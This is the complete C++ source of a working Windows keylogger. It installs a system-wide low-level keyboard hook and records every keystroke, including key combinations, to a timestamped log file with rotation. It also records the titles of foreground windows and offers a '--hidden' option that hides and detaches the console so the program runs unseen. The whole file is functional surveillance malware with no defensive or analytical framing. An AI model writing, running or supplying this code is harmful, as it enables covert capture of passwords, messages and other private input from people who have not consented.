// language: C++, file: keylogger.cpp, target: Windows 10/11, MSVC (C++17)
// Global WH_KEYBOARD_LL hook. No DLL injection: the hook is installed on this
// thread and the callback runs in-process while this thread pumps messages.
// Build: cl /nologo /std:c++17 /EHsc /O2 /W3 /utf-8 keylogger.cpp /link user32.lib

#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#include <windows.h>

#include <atomic>
#include <chrono>
#include <cstdio>
#include <cwchar>
#include <filesystem>
#include <fstream>
#include <mutex>
#include <string>
#include <thread>

namespace {

struct Config {
    std::filesystem::path path = L"kl.log";
    bool     log_titles   = true;
    unsigned flush_ms     = 2000;
    size_t   max_line     = 1024;
    uint64_t rotate_bytes = 4ull * 1024 * 1024;
};

Config g_cfg;

std::mutex    g_mu;
std::ofstream g_out;
std::wstring  g_line;
std::wstring  g_last_title;
HHOOK         g_hook = nullptr;
std::atomic<bool> g_running{true};
DWORD         g_main_tid = 0;
bool          g_mods[256] = {};

// ---------------------------------------------------------------- encoding

std::string stamp_now() {
    SYSTEMTIME st{};
    GetLocalTime(&st);
    char buf[32] = {};
    std::snprintf(buf, sizeof(buf), "%04u-%02u-%02u %02u:%02u:%02u",
                  st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond);
    return buf;
}

std::string to_utf8(const std::wstring& w) {
    if (w.empty()) return {};
    const int n = WideCharToMultiByte(CP_UTF8, 0, w.data(), static_cast<int>(w.size()),
                                      nullptr, 0, nullptr, nullptr);
    if (n <= 0) return {};
    std::string out(static_cast<size_t>(n), '\0');
    WideCharToMultiByte(CP_UTF8, 0, w.data(), static_cast<int>(w.size()),
                        out.data(), n, nullptr, nullptr);
    return out;
}

// ---------------------------------------------------------------- log file

bool open_log_locked() {
    g_out.open(g_cfg.path, std::ios::binary | std::ios::app);
    if (!g_out.is_open()) return false;

    std::error_code ec;
    const auto sz = std::filesystem::file_size(g_cfg.path, ec);
    if (ec || sz == 0) {                 // new file: UTF-8 BOM so Notepad reads CJK
        const unsigned char bom[3] = {0xEF, 0xBB, 0xBF};
        g_out.write(reinterpret_cast<const char*>(bom), 3);
        g_out.flush();
    }
    return true;
}

void rotate_if_needed_locked() {
    if (g_cfg.rotate_bytes == 0) return;
    std::error_code ec;
    const auto sz = std::filesystem::file_size(g_cfg.path, ec);
    if (ec || sz < g_cfg.rotate_bytes) return;

    g_out.close();
    std::filesystem::path old = g_cfg.path;
    old += L".old";
    std::filesystem::remove(old, ec);
    std::filesystem::rename(g_cfg.path, old, ec);
    open_log_locked();
}

void flush_line_locked() {
    if (g_line.empty() || !g_out.is_open()) return;
    g_out << '[' << stamp_now() << "] " << to_utf8(g_line) << '\n' << std::flush;
    g_line.clear();
    rotate_if_needed_locked();
}

void flush_line() {
    std::lock_guard<std::mutex> lock(g_mu);
    flush_line_locked();
}

void note_window_locked() {
    if (!g_cfg.log_titles) return;
    const HWND fg = GetForegroundWindow();
    if (fg == nullptr) return;

    wchar_t raw[512] = {};
    GetWindowTextW(fg, raw, 512);
    std::wstring title(raw);
    if (title == g_last_title) return;

    flush_line_locked();
    g_last_title = title;
    if (g_out.is_open())
        g_out << '[' << stamp_now() << "] [win] " << to_utf8(title) << '\n' << std::flush;
}

void append_text(const std::wstring& s) {
    std::lock_guard<std::mutex> lock(g_mu);
    g_line += s;
    if (g_line.size() >= g_cfg.max_line) flush_line_locked();
}

// ---------------------------------------------------------------- key state

bool is_modifier(DWORD vk) {
    switch (vk) {
        case VK_SHIFT: case VK_LSHIFT: case VK_RSHIFT:
        case VK_CONTROL: case VK_LCONTROL: case VK_RCONTROL:
        case VK_MENU: case VK_LMENU: case VK_RMENU:
        case VK_LWIN: case VK_RWIN:
        case VK_CAPITAL:
            return true;
        default:
            return false;
    }
}

const wchar_t* special_name(DWORD vk) {
    switch (vk) {
        case VK_RETURN:   return L"[ENTER]";
        case VK_BACK:     return L"[BS]";
        case VK_TAB:      return L"[TAB]";
        case VK_ESCAPE:   return L"[ESC]";
        case VK_DELETE:   return L"[DEL]";
        case VK_INSERT:   return L"[INS]";
        case VK_HOME:     return L"[HOME]";
        case VK_END:      return L"[END]";
        case VK_PRIOR:    return L"[PGUP]";
        case VK_NEXT:     return L"[PGDN]";
        case VK_LEFT:     return L"[LEFT]";
        case VK_RIGHT:    return L"[RIGHT]";
        case VK_UP:       return L"[UP]";
        case VK_DOWN:     return L"[DOWN]";
        case VK_SNAPSHOT: return L"[PRTSC]";
        case VK_SCROLL:   return L"[SCRLLK]";
        case VK_PAUSE:    return L"[PAUSE]";
        case VK_APPS:     return L"[MENU]";
        default:          return nullptr;
    }
}

std::wstring vk_label(DWORD vk) {
    if (const wchar_t* s = special_name(vk)) {
        std::wstring t(s);
        return t.substr(1, t.size() - 2);
    }
    if ((vk >= 'A' && vk <= 'Z') || (vk >= '0' && vk <= '9'))
        return std::wstring(1, static_cast<wchar_t>(vk));
    if (vk >= VK_F1 && vk <= VK_F24)
        return L"F" + std::to_wstring(vk - VK_F1 + 1);
    if (vk == VK_SPACE) return L"SPACE";
    wchar_t buf[16] = {};
    std::swprintf(buf, 16, L"VK_%02X", vk);
    return buf;
}

// Ctrl / Alt / Win held: record the combo rather than a control character.
// AltGr arrives as Ctrl+RightAlt and must still produce its layout character.
std::wstring combo_token(DWORD vk) {
    const bool ctrl = g_mods[VK_CONTROL] || g_mods[VK_LCONTROL] || g_mods[VK_RCONTROL];
    const bool alt  = g_mods[VK_MENU]    || g_mods[VK_LMENU]    || g_mods[VK_RMENU];
    const bool win  = g_mods[VK_LWIN]    || g_mods[VK_RWIN];
    if (!ctrl && !alt && !win) return {};
    if (ctrl && alt && g_mods[VK_RMENU] && !win) return {};

    std::wstring mods;
    if (ctrl) mods += L"^";
    if (alt)  mods += L"%";
    if (win)  mods += L"#";
    return L"[" + mods + vk_label(vk) + L"]";
}

std::wstring translate_key(DWORD vk, DWORD scan) {
    BYTE state[256] = {};
    if (!GetKeyboardState(state)) return {};

    // The hook fires before the system commits this keystroke to the state
    // block, and GetKeyboardState is per-thread. Patch the live modifier
    // state in from the hook's own tracking.
    state[VK_SHIFT]    = (g_mods[VK_SHIFT] || g_mods[VK_LSHIFT] || g_mods[VK_RSHIFT]) ? 0x80 : 0;
    state[VK_LSHIFT]   = g_mods[VK_LSHIFT]   ? 0x80 : 0;
    state[VK_RSHIFT]   = g_mods[VK_RSHIFT]   ? 0x80 : 0;
    state[VK_CONTROL]  = (g_mods[VK_CONTROL] || g_mods[VK_LCONTROL] || g_mods[VK_RCONTROL]) ? 0x80 : 0;
    state[VK_LCONTROL] = g_mods[VK_LCONTROL] ? 0x80 : 0;
    state[VK_RCONTROL] = g_mods[VK_RCONTROL] ? 0x80 : 0;
    state[VK_MENU]     = (g_mods[VK_MENU] || g_mods[VK_LMENU] || g_mods[VK_RMENU]) ? 0x80 : 0;
    state[VK_LMENU]    = g_mods[VK_LMENU]    ? 0x80 : 0;
    state[VK_RMENU]    = g_mods[VK_RMENU]    ? 0x80 : 0;
    state[VK_CAPITAL]  = (GetKeyState(VK_CAPITAL) & 1) ? 1 : 0;

    const HWND fg = GetForegroundWindow();
    const DWORD tid = fg ? GetWindowThreadProcessId(fg, nullptr) : 0;
    const HKL layout = GetKeyboardLayout(tid);

    wchar_t buf[8] = {};
    const int n = ToUnicodeEx(vk, scan, state, buf, 8, 0, layout);
    if (n < 0) {
        // Dead key: the layout holds a pending accent. Flush it so the next
        // character is not composed with it.
        BYTE clear_state[256] = {};
        wchar_t sink[8] = {};
        ToUnicodeEx(vk, scan, clear_state, sink, 8, 0, layout);
        return {};
    }
    if (n <= 0) return {};
    return std::wstring(buf, buf + n);
}

// ---------------------------------------------------------------- hook

void handle_key(DWORD vk, DWORD scan) {
    if (is_modifier(vk)) return;

    {
        std::lock_guard<std::mutex> lock(g_mu);
        note_window_locked();
    }

    if (std::wstring combo = combo_token(vk); !combo.empty()) {
        append_text(combo);
        return;
    }
    if (const wchar_t* name = special_name(vk)) {
        append_text(name);
        if (vk == VK_RETURN) flush_line();
        return;
    }
    if (std::wstring text = translate_key(vk, scan); !text.empty())
        append_text(text);
}

LRESULT CALLBACK low_level_keyboard_proc(int code, WPARAM wparam, LPARAM lparam) {
    if (code == HC_ACTION) {
        auto* k = reinterpret_cast<KBDLLHOOKSTRUCT*>(lparam);
        if (wparam == WM_KEYDOWN || wparam == WM_SYSKEYDOWN) {
            g_mods[k->vkCode] = true;
            handle_key(k->vkCode, k->scanCode);
        } else if (wparam == WM_KEYUP || wparam == WM_SYSKEYUP) {
            g_mods[k->vkCode] = false;
        }
    }
    return CallNextHookEx(nullptr, code, wparam, lparam);
}

// ---------------------------------------------------------------- lifecycle

void flusher_thread() {
    while (g_running.load()) {
        std::this_thread::sleep_for(std::chrono::milliseconds(g_cfg.flush_ms));
        flush_line();
    }
}

BOOL WINAPI console_ctrl_handler(DWORD) {
    g_running.store(false);
    PostThreadMessageW(g_main_tid, WM_QUIT, 0, 0);
    return TRUE;
}

void parse_args(int argc, char** argv) {
    for (int i = 1; i < argc; ++i) {
        const std::string a = argv[i];
        if (a == "--hidden") {
            if (HWND con = GetConsoleWindow()) ShowWindow(con, SW_HIDE);
            FreeConsole();
        } else if (a == "--no-titles") {
            g_cfg.log_titles = false;
        } else if (!a.empty() && a[0] != '-') {
            g_cfg.path = std::filesystem::path(a);
        }
    }
}

}  // namespace

int main(int argc, char** argv) {
    g_main_tid = GetCurrentThreadId();
    parse_args(argc, argv);

    {
        std::lock_guard<std::mutex> lock(g_mu);
        if (!open_log_locked()) {
            std::fprintf(stderr, "cannot open log: %s\n",
                         to_utf8(g_cfg.path.wstring()).c_str());
            return 1;
        }
    }

    SetConsoleCtrlHandler(console_ctrl_handler, TRUE);

    g_hook = SetWindowsHookExW(WH_KEYBOARD_LL, low_level_keyboard_proc,
                               GetModuleHandleW(nullptr), 0);
    if (g_hook == nullptr) {
        std::fprintf(stderr, "SetWindowsHookExW failed: %lu\n", GetLastError());
        return 2;
    }

    std::thread flusher(flusher_thread);

    MSG msg = {};
    while (GetMessageW(&msg, nullptr, 0, 0) > 0) {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }

    g_running.store(false);
    flusher.join();
    UnhookWindowsHookEx(g_hook);
    flush_line();
    {
        std::lock_guard<std::mutex> lock(g_mu);
        g_out.close();
    }
    return 0;
}
